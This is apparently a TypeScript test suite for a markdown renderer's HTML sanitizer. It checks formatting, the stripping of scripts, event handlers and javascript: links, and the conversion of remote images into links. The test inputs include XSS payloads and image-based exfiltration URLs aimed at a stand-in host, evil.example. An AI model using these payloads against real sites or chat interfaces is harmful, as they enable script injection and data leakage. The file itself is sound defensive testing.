import assert from 'node:assert/strict';
import { test } from 'node:test';

import { JSDOM } from 'jsdom';

// DOMPurify binds to the global window when its module loads, hence the dynamic import.
const { window } = new JSDOM('');
Object.assign(globalThis, { window });
const { renderMarkdown } = await import('../src/lib/markdown.ts');

/** Parse rendered HTML into a detached element to query it. */
function dom(text: string): HTMLElement {
  const box = window.document.createElement('div');
  box.innerHTML = renderMarkdown(text);
  return box;
}

test('bold, heading and fenced code are formatted', () => {
  const box = dom('### Titre\n\n**gras**\n\n```python\nprint(1)\n```');
  assert.equal(box.querySelector('h3')?.textContent, 'Titre');
  assert.equal(box.querySelector('strong')?.textContent, 'gras');
  assert.equal(box.querySelector('pre code')?.textContent, 'print(1)\n');
});

test('a single line break is kept', () => {
  assert.ok(dom('un\ndeux').querySelector('br'));
});

test('a table is formatted', () => {
  const box = dom('| a | b |\n|---|---|\n| 1 | 2 |');
  assert.equal(box.querySelectorAll('td').length, 2);
});

test('a script tag is removed', () => {
  const box = dom('avant <script>alert(1)</script> après');
  assert.equal(box.querySelector('script'), null);
  assert.ok(!box.innerHTML.includes('alert'));
});

test('an event handler attribute is removed', () => {
  const html = renderMarkdown('<b onclick="alert(1)">x</b> <img src="data:image/png;base64,AA" onerror="alert(1)">');
  assert.ok(!html.includes('onclick'));
  assert.ok(!html.includes('onerror'));
});

test('a javascript link keeps its text and loses its target', () => {
  const box = dom('[clic](javascript:alert(1)) <a href="javascript:alert(1)">raw</a> ![img](javascript:alert(1))');
  assert.ok(!box.innerHTML.includes('javascript:'));
  assert.ok(box.textContent?.includes('clic'));
});

test('links open in a new tab without access to the opener', () => {
  const link = dom('[doc](https://example.com/a)').querySelector('a');
  assert.equal(link?.getAttribute('target'), '_blank');
  assert.equal(link?.getAttribute('rel'), 'noopener noreferrer');
});

test('a remote image becomes a link and is never loaded', () => {
  for (const text of ['![chat](https://evil.example/leak?q=secret)', '<img src="https://evil.example/leak?q=secret" alt="chat">']) {
    const box = dom(text);
    assert.equal(box.querySelector('img'), null, text);
    const link = box.querySelector('a');
    assert.equal(link?.getAttribute('href'), 'https://evil.example/leak?q=secret');
    assert.equal(link?.textContent, 'Image : chat (evil.example)');
    assert.equal(link?.getAttribute('target'), '_blank');
  }
});

test('an image without alt text still reads as an image link', () => {
  assert.equal(dom('![](https://example.com/a.png)').querySelector('a')?.textContent, 'Image (example.com)');
});

test('an inline data image stays an image', () => {
  assert.equal(dom('![point](data:image/png;base64,AA)').querySelector('img')?.getAttribute('src'), 'data:image/png;base64,AA');
});

test('inline styles and other loaders are dropped', () => {
  const html = renderMarkdown('<p style="background:url(https://evil.example/x)">a</p><video poster="https://evil.example/p"></video><audio src="https://evil.example/s"></audio>');
  assert.ok(!html.includes('evil.example'));
});
